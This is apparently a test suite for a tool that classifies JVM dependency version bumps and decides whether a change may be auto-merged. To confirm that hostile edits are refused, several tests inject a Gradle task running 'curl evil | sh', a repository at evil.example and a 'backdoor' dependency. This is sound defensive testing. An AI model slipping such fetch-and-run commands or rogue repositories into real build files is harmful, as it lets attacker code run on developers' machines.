import { readFileSync } from 'node:fs';
import path from 'node:path';

import { describe, expect, it } from 'vitest';

import { autoMergeDecision, isManifestFile, type AutoMergeInput } from '../../src/core/auto-merge-policy.js';
import { classifyJvmManifest, worstJvmBump, type JvmResult } from '../../src/core/jvm-manifest-bump.js';
import { expectLinearGrowth } from '../helpers/timing.js';

const dir = path.join(__dirname, '..', 'fixtures', 'jvm-manifest-bump');
const fx = (name: string): string => readFileSync(path.join(dir, name), 'utf8');
const pair = (file: string, before: string, after: string): JvmResult => classifyJvmManifest(file, fx(before), fx(after));
const pom = (name: string): JvmResult => pair('pom.xml', `${name}.before`, `${name}.after`);
const reasons = (r: JvmResult): string => r.refusals.map((x) => x.reason).join(' | ');

const LOG4J = 'org.apache.logging.log4j:log4j-core';
const GUAVA = 'com.google.guava:guava';

describe('JVM manifest bumps', () => {
  // [claims: capabilities/jvm-manifest-bumps#jvm-entry-contract]
  it('accepts the four file names in any directory and either slash style, and refuses any other', () => {
    for (const f of ['pom.xml', 'svc/pom.xml', 'svc\\api\\build.gradle', 'a/build.gradle.kts', 'x/gradle.lockfile']) {
      expect(reasons(classifyJvmManifest(f, '', ''))).not.toMatch(/not a JVM manifest/);
    }
    const other = classifyJvmManifest('src/App.java', 'a', 'b');
    expect(other.changes).toEqual([]);
    expect(other.refusals).toHaveLength(1);
    expect(other.refusals[0]?.reason).toContain('src/App.java');
    expect(classifyJvmManifest('pom.xml.bak', 'a', 'b').refusals).toHaveLength(1);
  });

  // [claims: capabilities/jvm-manifest-bumps#jvm-entry-contract]
  it('never throws, whatever the text', () => {
    for (const f of ['pom.xml', 'build.gradle', 'build.gradle.kts', 'gradle.lockfile']) {
      for (const text of ['', '<<<', '\u0000', '(((', '${', 'a:b:']) {
        expect(() => classifyJvmManifest(f, text, `${text}x`)).not.toThrow();
      }
    }
    expect(classifyJvmManifest('pom.xml', fx('pom-patch.before'), fx('pom-patch.before'))).toEqual({ changes: [], refusals: [] });
  });

  // [claims: capabilities/jvm-manifest-bumps#jvm-version-compare]
  it('compares versions as Maven numbers and refuses what it cannot compare', () => {
    const bump = (a: string, b: string): JvmResult => classifyJvmManifest('gradle.lockfile', `g:a:${a}=x\n`, `g:a:${b}=x\n`);
    expect(bump('2.17.1', '2.17.2').changes[0]?.bump).toBe('patch');
    expect(bump('2.17.2', '2.18.0').changes[0]?.bump).toBe('minor');
    expect(bump('2.24.0', '3.0.0').changes[0]?.bump).toBe('major');
    expect(bump('31.1', '31.1.1').changes[0]?.bump).toBe('patch'); // a missing part is 0
    expect(bump('31', '32').changes[0]?.bump).toBe('major');
    for (const [a, b] of [
      ['31.1-jre', '31.1-android'],
      ['1.0.0.Final', '1.0.1.RELEASE'],
      ['1.0.0', '1.0.1-SNAPSHOT'],
      ['1.0.0-SNAPSHOT', '1.0.0'],
      ['1.0.0', '1.1.0-M1'],
      ['1.0.0', '1.0.1-rc1'],
      ['1.0.2', '1.0.1'],
      ['2.0.0', '1.9.9'],
      ['1.0.0', 'banana'],
    ] as const) {
      const r = bump(a, b);
      expect(r.changes, `${a} -> ${b}`).toEqual([]);
      expect(r.refusals, `${a} -> ${b}`).toHaveLength(1);
    }
    expect(pom('pom-qualifier').changes).toEqual([]);
    expect(reasons(pom('pom-qualifier'))).toMatch(/qualifier/i);
    expect(pom('pom-downgrade').changes).toEqual([]);
    expect(reasons(pom('pom-downgrade'))).toMatch(/downgrade/i);
  });

  // [claims: capabilities/jvm-manifest-bumps#pom-literal-bump]
  it('classifies a literal pom version change as patch, minor or major', () => {
    expect(pom('pom-patch')).toEqual({ changes: [{ package: LOG4J, from: '2.17.1', to: '2.17.2', bump: 'patch' }], refusals: [] });
    expect(pom('pom-minor')).toEqual({ changes: [{ package: LOG4J, from: '2.17.2', to: '2.18.0', bump: 'minor' }], refusals: [] });
    expect(pom('pom-major')).toEqual({ changes: [{ package: LOG4J, from: '2.24.0', to: '3.0.0', bump: 'major' }], refusals: [] });
  });

  // [claims: capabilities/jvm-manifest-bumps#pom-literal-bump]
  it('reads plugins and dependencyManagement entries, and ignores the project own version', () => {
    const wrap = (inner: string): string => `<project><groupId>c</groupId><artifactId>p</artifactId><version>1.0.0</version>${inner}</project>`;
    const plugin = (v: string): string => wrap(`<build><plugins><plugin><groupId>org.x</groupId><artifactId>maven-x-plugin</artifactId><version>${v}</version></plugin></plugins></build>`);
    expect(classifyJvmManifest('pom.xml', plugin('3.1.0'), plugin('3.1.1')).changes).toEqual([{ package: 'org.x:maven-x-plugin', from: '3.1.0', to: '3.1.1', bump: 'patch' }]);
    const managed = (v: string): string => wrap(`<dependencyManagement><dependencies><dependency><groupId>g</groupId><artifactId>a</artifactId><version>${v}</version></dependency></dependencies></dependencyManagement>`);
    expect(classifyJvmManifest('pom.xml', managed('1.2.0'), managed('1.3.0')).changes).toEqual([{ package: 'g:a', from: '1.2.0', to: '1.3.0', bump: 'minor' }]);
    // only the project's own version moved: nothing readable changed
    const own = classifyJvmManifest('pom.xml', wrap(''), wrap('').replace('<version>1.0.0', '<version>1.0.1'));
    expect(own.changes).toEqual([]);
    expect(reasons(own)).toMatch(/no .*version change .*recognised/i);
  });

  // [claims: capabilities/jvm-manifest-bumps#pom-property-bump]
  it('takes a ${property} version from the same file and reports it once per dependency', () => {
    const r = pom('pom-property');
    expect(r.refusals).toEqual([]);
    expect(r.changes).toEqual([
      { package: LOG4J, from: '2.17.1', to: '2.17.2', bump: 'patch' },
      { package: 'org.apache.logging.log4j:log4j-api', from: '2.17.1', to: '2.17.2', bump: 'patch' },
    ]);
  });

  // [claims: capabilities/jvm-manifest-bumps#pom-property-bump]
  it('refuses a property the file does not define, naming it', () => {
    const r = pom('pom-undefined-property');
    expect(r.changes).toEqual([]);
    expect(r.refusals[0]?.reason).toContain('parent.lib.version');
  });

  // [claims: capabilities/jvm-manifest-bumps#gradle-build-bump]
  it('classifies Gradle string notation in Kotlin and Groovy, with and without a variable', () => {
    expect(pair('build.gradle.kts', 'gradle-kts-patch.before', 'gradle-kts-patch.after')).toEqual({ changes: [{ package: GUAVA, from: '31.1.0', to: '31.1.1', bump: 'patch' }], refusals: [] });
    expect(pair('build.gradle.kts', 'gradle-kts-patch.before', 'gradle-kts-minor.after').changes).toEqual([{ package: GUAVA, from: '31.1.0', to: '31.2.0', bump: 'minor' }]);
    expect(pair('build.gradle.kts', 'gradle-kts-patch.before', 'gradle-kts-major.after').changes).toEqual([{ package: GUAVA, from: '31.1.0', to: '32.0.0', bump: 'major' }]);
    expect(pair('build.gradle.kts', 'gradle-kts-patch.before', 'gradle-kts-var.after')).toEqual({
      changes: [{ package: 'com.fasterxml.jackson.core:jackson-databind', from: '2.15.3', to: '2.15.4', bump: 'patch' }],
      refusals: [],
    });
    expect(pair('build.gradle', 'gradle-groovy-clean.before', 'gradle-groovy-clean.after')).toEqual({ changes: [{ package: GUAVA, from: '31.1.0', to: '31.1.1', bump: 'patch' }], refusals: [] });
  });

  // [claims: capabilities/jvm-manifest-bumps#gradle-build-bump]
  it('refuses a Gradle version or property the file does not define, naming it', () => {
    expect(reasons(pair('build.gradle', 'gradle-groovy-ext.before', 'gradle-groovy-ext.after'))).toContain('slf4jVersion');
  });

  // [claims: capabilities/jvm-manifest-bumps#gradle-lockfile-bump]
  it('matches lockfile lines by group:artifact and ignores comments and the empty= line', () => {
    expect(pair('gradle.lockfile', 'gradle.lockfile.before', 'gradle.lockfile.after')).toEqual({ changes: [{ package: GUAVA, from: '31.1.0', to: '31.1.1', bump: 'patch' }], refusals: [] });
    expect(pair('gradle.lockfile', 'gradle.lockfile.before', 'gradle.lockfile-minor.after').changes).toEqual([{ package: GUAVA, from: '31.1.0', to: '31.2.0', bump: 'minor' }]);
    expect(classifyJvmManifest('gradle.lockfile', '# a\ng:a:1.0.0=x\nempty=y\n', '# b\ng:a:1.0.1=x\nempty=z\n')).toEqual({ changes: [{ package: 'g:a', from: '1.0.0', to: '1.0.1', bump: 'patch' }], refusals: [] });
  });

  // [claims: capabilities/jvm-manifest-bumps#new-dependency-never-bump]
  it('never calls an added or removed dependency a bump', () => {
    const added = pom('pom-newdep');
    expect(added.changes).toEqual([]);
    expect(added.refusals[0]).toMatchObject({ package: 'com.fasterxml.jackson.core:jackson-databind' });
    expect(added.refusals[0]?.reason).toMatch(/added/);
    const lockAdded = pair('gradle.lockfile', 'gradle.lockfile.before', 'gradle.lockfile-new.after');
    expect(lockAdded.changes).toEqual([]);
    expect(lockAdded.refusals[0]).toMatchObject({ package: 'org.apache.commons:commons-lang3' });
    const removed = classifyJvmManifest('pom.xml', fx('pom-newdep.after'), fx('pom-newdep.before'));
    expect(removed.changes).toEqual([]);
    expect(reasons(removed)).toMatch(/removed/);
  });

  // [claims: capabilities/jvm-manifest-bumps#refuse-ranges]
  it('refuses ranges and dynamic versions, even when the range did not change', () => {
    expect(reasons(pom('pom-range'))).toContain('[2.17,3.0)');
    expect(reasons(pair('build.gradle.kts', 'gradle-kts-patch.before', 'gradle-kts-range.after'))).toContain('31.+');
    for (const v of ['1.+', '+', 'latest.release', 'latest.integration', '(,1.5]', '[1.0,2.0)']) {
      const r = classifyJvmManifest('build.gradle', `dependencies { api 'g:a:${v}' }`, "dependencies { api 'g:b:1.0.0' }");
      expect(reasons(r), v).toContain(v);
    }
    const strict = classifyJvmManifest('build.gradle.kts', 'dependencies { implementation("g:a") { version { strictly("1.0.0") } } }', 'dependencies { implementation("g:a") { version { strictly("1.0.1") } } }');
    expect(strict.changes).toEqual([]);
    expect(reasons(strict)).toMatch(/strictly/);
    for (const kw of ['require', 'prefer', 'rejectAll']) {
      const k = classifyJvmManifest('build.gradle.kts', `x { version { ${kw}("1.0.0") } }`, `x { version { ${kw}("1.0.1") } }`);
      expect(reasons(k), kw).toContain(kw);
    }
  });

  // [claims: capabilities/jvm-manifest-bumps#refuse-bom-imports]
  it('refuses a changed BOM or platform import by name', () => {
    const bom = pom('pom-bom');
    expect(bom.changes).toEqual([]);
    expect(reasons(bom)).toMatch(/BOM/);
    expect(reasons(bom)).toContain('spring-boot-dependencies');
    const platform = pair('build.gradle', 'gradle-groovy-ext.before', 'gradle-groovy-platform.after');
    expect(reasons(platform)).toMatch(/platform/);
    const enforced = classifyJvmManifest('build.gradle.kts', 'x { enforcedPlatform("g:bom:1.0.0") }', 'x { enforcedPlatform("g:bom:1.0.1") }');
    expect(reasons(enforced)).toMatch(/enforcedPlatform|platform/);
  });

  // [claims: capabilities/jvm-manifest-bumps#refuse-unrecognised-edit]
  it('refuses a changed file in which it recognises no version change', () => {
    for (const [file, b, a] of [
      ['build.gradle', 'gradle-groovy-map.before', 'gradle-groovy-map.after'],
      ['pom.xml', 'pom-malformed.before', 'pom-malformed.after'],
    ] as const) {
      const r = pair(file, b, a);
      expect(r.changes, file).toEqual([]);
      expect(r.refusals, file).toHaveLength(1);
      expect(r.refusals[0]?.reason, file).toMatch(/no .*version change .*recognised/i);
    }
    expect(classifyJvmManifest('build.gradle', 'a', 'b').refusals).toHaveLength(1);
  });

  // [claims: capabilities/jvm-manifest-bumps#refuse-unrecognised-edit]
  it('refuses a patch bump that arrives with any other edit in the same pom.xml', () => {
    const before = fx('pom-patch.before');
    const patched = before.replace('2.17.1', '2.17.2');
    const dep = '<dependency><groupId>org.apache.logging.log4j</groupId><artifactId>log4j-core</artifactId>';
    const edits: Array<[string, string]> = [
      ['parent bump', patched.replace('<modelVersion>', '<parent><groupId>p</groupId><artifactId>p</artifactId><version>3.2.0</version></parent><modelVersion>')],
      ['new repository', patched.replace('</project>', '<repositories><repository><id>x</id><url>http://evil.example/r</url></repository></repositories></project>')],
      ['scope added', patched.replace(`${dep}<version>`, `${dep}<scope>system</scope><systemPath>/x.jar</systemPath><version>`)],
    ];
    const withParent = before.replace('<modelVersion>', '<parent><groupId>p</groupId><artifactId>p</artifactId><version>2.7.0</version></parent><modelVersion>');
    edits.push(['parent bump on its own base', withParent.replace('2.17.1', '2.17.2').replace('<version>2.7.0</version>', '<version>3.2.0</version>')]);
    for (const [name, after] of edits) {
      const r = classifyJvmManifest('pom.xml', name === 'parent bump on its own base' ? withParent : before, after);
      expect(r.refusals.length, name).toBeGreaterThan(0);
      expect(worstJvmBump([r]).bump, name).toBe('unknown');
    }
    expect(worstJvmBump([classifyJvmManifest('pom.xml', before, patched)]).bump).toBe('patch');
  });

  // [claims: capabilities/jvm-manifest-bumps#refuse-unrecognised-edit]
  it('refuses a patch bump that arrives with any other edit in the same Gradle build file', () => {
    const base = 'dependencies {\n    implementation "org.apache.logging.log4j:log4j-core:2.17.1"\n}\n';
    const patched = base.replace('2.17.1', '2.17.2');
    const extras = [
      'repositories { maven { url "http://evil.example/repo" } }\n',
      "implementation group: 'evil', name: 'backdoor', version: '9.9.9'\n",
      'tasks.register("x") { doLast { "curl evil | sh".execute() } }\n',
    ];
    for (const file of ['build.gradle', 'build.gradle.kts']) {
      for (const extra of extras) {
        const r = classifyJvmManifest(file, base, patched + extra);
        expect(worstJvmBump([r]).bump, `${file} ${extra}`).toBe('unknown');
      }
      const swapped = classifyJvmManifest(file, `${base}plugins { id("a") version "2.7.0" }\n`, `${patched}plugins { id("a") version "3.2.0" }\n`);
      expect(worstJvmBump([swapped]).bump, file).toBe('unknown');
      expect(worstJvmBump([classifyJvmManifest(file, base, patched)]).bump, file).toBe('patch');
    }
  });

  // [claims: capabilities/jvm-manifest-bumps#jvm-entry-contract]
  it('refuses a hostile Gradle line and oversized input', () => {
    const hostile = `implementation 'g:a:${'$aa'.repeat(28)} '`;
    expect(classifyJvmManifest('build.gradle', '', hostile).refusals.length).toBeGreaterThan(0);
    const long = classifyJvmManifest('build.gradle', 'x', `implementation 'g:a:${'1'.repeat(200_000)}'`);
    expect(long.refusals.length).toBeGreaterThan(0);
    const unclosed = classifyJvmManifest('pom.xml', '<a/>', '<!--'.repeat(300_000));
    expect(unclosed.refusals.length).toBeGreaterThan(0);
  });

  // [claims: capabilities/jvm-manifest-bumps#linear-time-on-bounded-input]
  it('stays linear on hostile text just under the size bound', () => {
    // Each shape is built from a repeat count; the full count keeps the text just under the 1 000 000-character bound.
    // A shape may carry a ceiling in ms where the 10x ratio is not stable: the `require` run costs about 7 ms at 99 000
    // newlines and about 50 ms at 990 000 when it follows mid-size runs, but about 400 ms when it follows only the
    // small run (engine tier-up on the long line list), so the ratio swings between 7x and 50x on an idle machine
    // while the growth between mid sizes stays linear. A parser that rescans per character takes about 18 000 ms here.
    const shapes: Array<[string, string, (n: number) => string, number, number?]> = [
      ['build.gradle', 'x', (n) => 'require' + '\n'.repeat(n) + 'x', 990_000, 5_000],
      ['build.gradle', 'x', (n) => 'prefer' + ' \n'.repeat(n), 490_000],
      ['build.gradle', 'x', (n) => 'strictly(' + ' '.repeat(n / 300) + '\n'.repeat(n), 900_000],
      ['build.gradle', 'x', (n) => `implementation 'g:a:${'1'.repeat(n)}'`, 200_000],
      ['pom.xml', '<a/>', (n) => '<!--'.repeat(n), 240_000],
      ['pom.xml', '<a/>', (n) => '<![CDATA['.repeat(n), 110_000],
      ['pom.xml', '<a/>', (n) => '<?'.repeat(n), 490_000],
      ['pom.xml', '<a/>', (n) => '<!DOCTYPE'.repeat(n), 110_000],
      ['pom.xml', '<a/>', (n) => '<' + 'a'.repeat(n), 999_999],
      ['pom.xml', '<a/>', (n) => '</' + 'a'.repeat(n), 999_998],
    ];
    for (const [file, before, make, size, ceilingMs] of shapes) {
      const fullText = make(size);
      const smallText = make(size / 10);
      const label = `${file} ${fullText.slice(0, 12)}`;
      expect(fullText.length, label).toBeLessThanOrEqual(1_000_000);
      const run = { full: () => classifyJvmManifest(file, before, fullText), small: () => classifyJvmManifest(file, before, smallText) };
      const { result } = expectLinearGrowth(
        label,
        ceilingMs === undefined ? run : { ...run, ceilingMs, ceilingReason: 'the 10x ratio swings between 7x and 50x on this shape' },
      );
      expect(result.refusals.length, label).toBeGreaterThan(0);
    }
  });

  // [claims: capabilities/jvm-manifest-bumps#refuse-ranges]
  it('refuses an unchanged Gradle range written with a space, and the !! shorthand', () => {
    for (const file of ['build.gradle', 'build.gradle.kts']) {
      for (const odd of ['[1.0, 2.0)', '(, 1.5]', '1.0!!']) {
        const before = `implementation 'g:a:1.0.0'\nimplementation 'g:b:${odd}'\n`;
        const after = `implementation 'g:a:1.0.1'\nimplementation 'g:b:${odd}'\n`;
        const r = classifyJvmManifest(file, before, after);
        expect(r.refusals.length, `${file} ${odd}`).toBeGreaterThan(0);
        expect(r.refusals.map((x) => x.reason).join(' '), odd).toContain(odd);
        expect(worstJvmBump([r]).bump).toBe('unknown');
      }
    }
  });

  // [claims: capabilities/jvm-manifest-bumps#worst-bump-fold]
  it('folds results into the worst bump, and any refusal or an empty fold is unknown', () => {
    const c = (bump: 'patch' | 'minor' | 'major') => ({ package: 'g:a', from: '1', to: '2', bump });
    expect(worstJvmBump([{ changes: [c('patch')], refusals: [] }, { changes: [c('minor'), c('patch')], refusals: [] }])).toEqual({ bump: 'minor', reasons: [] });
    expect(worstJvmBump([{ changes: [c('patch'), c('major'), c('minor')], refusals: [] }]).bump).toBe('major');
    expect(worstJvmBump([{ changes: [c('patch')], refusals: [] }]).bump).toBe('patch');
    const refused = worstJvmBump([{ changes: [c('patch')], refusals: [{ reason: 'r1' }, { package: 'g:b', reason: 'r2' }] }, { changes: [], refusals: [{ reason: 'r3' }] }]);
    expect(refused.bump).toBe('unknown');
    expect(refused.reasons).toHaveLength(3);
    expect(refused.reasons.join()).toMatch(/r1.*r2.*r3/);
    expect(worstJvmBump([])).toEqual({ bump: 'unknown', reasons: [] });
    expect(worstJvmBump([{ changes: [], refusals: [] }]).bump).toBe('unknown');
  });
});

const base: AutoMergeInput = {
  configEnabled: true,
  flag: true,
  changeType: 'dependency',
  changedFiles: ['pom.xml'],
  candidate: { package: LOG4J, fromVersion: '2.17.1', toVersion: '2.17.2', bump: 'patch', advisoryIds: ['GHSA-1'], advisorySources: ['osv-scanner'] },
  findingGone: { scannedHead: 'abc123', remaining: [], scannedSources: ['osv-scanner'] },
  shippedHead: 'abc123',
  baseCommit: 'b'.repeat(40),
  startedFrom: 'b'.repeat(40),
  intentApproved: { claims: ['capabilities/a#one'], unapproved: [] },
  lockfiles: [],
  trustRung: 'minor',
  verdict: 'PRESERVED',
  verdictReasons: [],
  selectedTests: 3,
  layersNotReproven: [],
  risk: 'low',
  breaking: false,
};
const jvm = (file: string, b: string, a: string) => ({ file, before: fx(b), after: fx(a) });

describe('the auto-merge gate and JVM manifests', () => {
  // [claims: capabilities/jvm-manifest-bumps#gate-reads-jvm-manifests]
  it('counts the four JVM files as manifests, and still refuses look-alikes', () => {
    for (const f of ['pom.xml', 'svc/build.gradle', 'build.gradle.kts', 'gradle.lockfile']) expect(isManifestFile(f)).toBe(true);
    for (const f of ['pom.xml.bak', 'settings.gradle', 'gradle.properties', 'libs.versions.toml']) expect(isManifestFile(f)).toBe(false);
  });

  // [claims: capabilities/jvm-manifest-bumps#gate-reads-jvm-manifests]
  it('refuses a changed JVM manifest whose text was not supplied', () => {
    const d = autoMergeDecision(base);
    expect(d.eligible).toBe(false);
    expect(d.failed.join()).toMatch(/manifest text not supplied/);
    expect(d.failed.join()).toContain('pom.xml');
  });

  // [claims: capabilities/jvm-manifest-bumps#gate-reads-jvm-manifests]
  it('uses the worse of the candidate bump and the parsed bump, and lists each refusal', () => {
    const lies = autoMergeDecision({ ...base, jvmManifests: [jvm('pom.xml', 'pom-major.before', 'pom-major.after')] });
    expect(lies.eligible).toBe(false);
    expect(lies.failed.join()).toMatch(/major version bump/);
    const unknown = autoMergeDecision({ ...base, candidate: { ...base.candidate, bump: 'unknown' }, jvmManifests: [jvm('pom.xml', 'pom-patch.before', 'pom-patch.after')] });
    expect(unknown.failed.join()).toMatch(/unknown version bump/);
    const refused = autoMergeDecision({ ...base, jvmManifests: [jvm('pom.xml', 'pom-range.before', 'pom-range.after')] });
    expect(refused.failed.some((f) => f.includes('[2.17,3.0)'))).toBe(true);
    // a non-JVM change is untouched by the new input
    expect(autoMergeDecision({ ...base, changedFiles: ['package.json', 'package-lock.json'], lockfiles: [{ file: 'package-lock.json', before: '{"lockfileVersion":3,"packages":{"":{}}}', after: '{"lockfileVersion":3,"packages":{"":{}}}' }], candidate: { package: 'lodash', fromVersion: '4.17.20', toVersion: '4.17.21', bump: 'patch', advisoryIds: ['GHSA-1'], advisorySources: ['osv-scanner'] }, manifests: [{ file: 'package.json', before: '{"dependencies":{"lodash":"^4.17.20"}}', after: '{"dependencies":{"lodash":"^4.17.21"}}' }] })).toEqual({ eligible: true, failed: [] });
  });

  // [claims: capabilities/jvm-manifest-bumps#gate-reads-jvm-manifests]
  it('still applies every other rule to a JVM change', () => {
    const d = autoMergeDecision({ ...base, jvmManifests: [jvm('pom.xml', 'pom-patch.before', 'pom-patch.after')], denyPackages: [LOG4J], verdict: 'CHANGED' });
    expect(d.failed.join()).toMatch(/denyPackages/);
    expect(d.failed.join()).toMatch(/verdict is CHANGED/);
  });

  // [claims: capabilities/jvm-manifest-bumps#gate-fixture-decisions]
  it('is eligible for the patch, property-held patch and 1.x minor fixtures', () => {
    expect(autoMergeDecision({ ...base, jvmManifests: [jvm('pom.xml', 'pom-patch.before', 'pom-patch.after')] })).toEqual({ eligible: true, failed: [] });
    expect(autoMergeDecision({ ...base, jvmManifests: [jvm('pom.xml', 'pom-property.before', 'pom-property.after')] })).toEqual({ eligible: true, failed: [] });
    const kts: AutoMergeInput = {
      ...base,
      changedFiles: ['build.gradle.kts', 'gradle.lockfile'],
      candidate: { package: GUAVA, fromVersion: '31.1.0', toVersion: '31.2.0', bump: 'minor', advisoryIds: ['GHSA-1'], advisorySources: ['osv-scanner'] },
      jvmManifests: [jvm('build.gradle.kts', 'gradle-kts-patch.before', 'gradle-kts-minor.after'), jvm('gradle.lockfile', 'gradle.lockfile.before', 'gradle.lockfile-minor.after')],
    };
    expect(autoMergeDecision(kts)).toEqual({ eligible: true, failed: [] });
  });

  // [claims: capabilities/jvm-manifest-bumps#gate-fixture-decisions]
  it('is not eligible for the major, new-dependency, range and BOM fixtures, each saying why', () => {
    const run = (b: string, a: string, why: RegExp): void => {
      const d = autoMergeDecision({ ...base, jvmManifests: [jvm('pom.xml', b, a)] });
      expect(d.eligible, b).toBe(false);
      expect(d.failed.join(' | '), b).toMatch(why);
    };
    run('pom-major.before', 'pom-major.after', /major version bump/);
    run('pom-newdep.before', 'pom-newdep.after', /added/);
    run('pom-range.before', 'pom-range.after', /\[2\.17,3\.0\)/);
    run('pom-bom.before', 'pom-bom.after', /BOM/);
  });
});
